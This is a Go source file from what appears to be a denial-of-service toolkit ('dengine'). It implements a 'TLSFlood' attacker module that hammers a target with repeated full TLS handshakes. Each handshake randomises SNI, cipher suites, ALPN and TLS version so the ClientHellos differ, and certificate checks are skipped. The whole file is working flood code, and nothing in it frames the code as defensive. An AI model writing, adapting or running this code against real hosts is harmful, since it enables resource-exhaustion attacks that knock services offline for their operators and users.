package methods

import (
	"crypto/tls"
	"fmt"
	"net"
	"strings"
	"sync/atomic"
	"time"

	"dengine/internal/engine"
	"dengine/internal/netutil"
)

func init() {
	engine.Register("tls", false, func() engine.Attacker { return &TLSFlood{} })
}

// tlsCipherSuites are the TLS 1.2 suites a Go client can offer. A random
// subset is picked for every handshake so each ClientHello differs.
var tlsCipherSuites = []uint16{
	tls.TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256,
	tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256,
	tls.TLS_RSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_RSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_RSA_WITH_AES_128_CBC_SHA,
	tls.TLS_RSA_WITH_AES_256_CBC_SHA,
	tls.TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA,
	tls.TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA,
	tls.TLS_ECDHE_ECDSA_WITH_AES_128_CBC_SHA,
	tls.TLS_ECDHE_ECDSA_WITH_AES_256_CBC_SHA,
}

// TLSFlood hammers a TLS endpoint with full handshakes: TCP connect, TLS
// ClientHello, handshake, close. Each connection uses a randomized SNI (when
// enabled), ALPN list, cipher-suite subset and TLS version floor.
type TLSFlood struct {
	addr         string
	sniBase      string
	sni          string
	randomSNI    bool
	randomCipher bool
	alpn         []string
	minVersion   uint16
	timeout      time.Duration
	closed       atomic.Bool
}

func (t *TLSFlood) Setup(cfg *engine.Config) error {
	t.addr = netutil.JoinHostPort(cfg.Target, cfg.Port)

	t.sni = strings.TrimSpace(cfg.StringOpt("sni", ""))
	t.sniBase = t.sni
	if t.sniBase == "" {
		t.sniBase = strings.TrimSpace(cfg.Target)
	}
	t.randomSNI = cfg.BoolOpt("random_sni", false)
	t.randomCipher = cfg.BoolOpt("random_ciphers", true)
	t.timeout = time.Duration(clampInt(cfg.IntOpt("timeout_ms", 3000), 50, 60000)) * time.Millisecond

	ver := strings.TrimPrefix(strings.ToLower(strings.TrimSpace(cfg.StringOpt("min_version", "1.2"))), "tls")
	switch ver {
	case "1", "1.0":
		t.minVersion = tls.VersionTLS10
	case "1.1":
		t.minVersion = tls.VersionTLS11
	case "1.2":
		t.minVersion = tls.VersionTLS12
	case "1.3":
		t.minVersion = tls.VersionTLS13
	default:
		return fmt.Errorf("invalid min_version %q (expected 1.0, 1.1, 1.2 or 1.3)", ver)
	}

	if raw := strings.TrimSpace(cfg.StringOpt("alpn", "h2,http/1.1")); raw != "" {
		if strings.EqualFold(raw, "none") {
			t.alpn = nil
		} else {
			for _, p := range strings.Split(raw, ",") {
				if p = strings.TrimSpace(p); p != "" {
					t.alpn = append(t.alpn, p)
				}
			}
		}
	}
	return nil
}

func (t *TLSFlood) serverName() string {
	name := t.sni
	if name == "" {
		name = t.sniBase
	}
	if t.randomSNI {
		name = netutil.RandString(8) + "." + strings.TrimPrefix(name, "*.")
	}
	return name
}

func randomCipherSubset() []uint16 {
	n := len(tlsCipherSuites)
	minCount := 3
	count := minCount + int(netutil.RandBigInt(int64(n-minCount+1)))
	if count > n {
		count = n
	}
	idx := make([]int, n)
	for i := range idx {
		idx[i] = i
	}
	for i := range count {
		j := i + int(netutil.RandBigInt(int64(n-i)))
		idx[i], idx[j] = idx[j], idx[i]
	}
	out := make([]uint16, count)
	for i := range count {
		out[i] = tlsCipherSuites[idx[i]]
	}
	return out
}

func (t *TLSFlood) handshakeConfig() *tls.Config {
	cfg := &tls.Config{
		InsecureSkipVerify: true, // scanning / stress target: certs are not checked
		ServerName:         t.serverName(),
		MinVersion:         t.minVersion,
		NextProtos:         t.alpn,
	}
	if t.randomCipher {
		cfg.CipherSuites = randomCipherSubset()
	}
	return cfg
}

// countingConn counts every byte read and written on the connection.
type countingConn struct {
	net.Conn
	total *atomic.Int64
}

func (c *countingConn) Write(p []byte) (int, error) {
	n, err := c.Conn.Write(p)
	c.total.Add(int64(n))
	return n, err
}

func (c *countingConn) Read(p []byte) (int, error) {
	n, err := c.Conn.Read(p)
	c.total.Add(int64(n))
	return n, err
}

func (t *TLSFlood) Strike(wid int) (int, error) {
	if t.closed.Load() {
		return 0, net.ErrClosed
	}
	d := net.Dialer{Timeout: t.timeout}
	raw, err := d.Dial("tcp", t.addr)
	if err != nil {
		return 0, err
	}

	var total atomic.Int64
	cc := &countingConn{Conn: raw, total: &total}
	_ = raw.SetDeadline(time.Now().Add(t.timeout))

	conn := tls.Client(cc, t.handshakeConfig())
	hErr := conn.Handshake()
	_ = conn.Close()

	if hErr != nil {
		return int(total.Load()), hErr
	}
	return int(total.Load()), nil
}

func (t *TLSFlood) Close() {
	t.closed.Store(true)
}
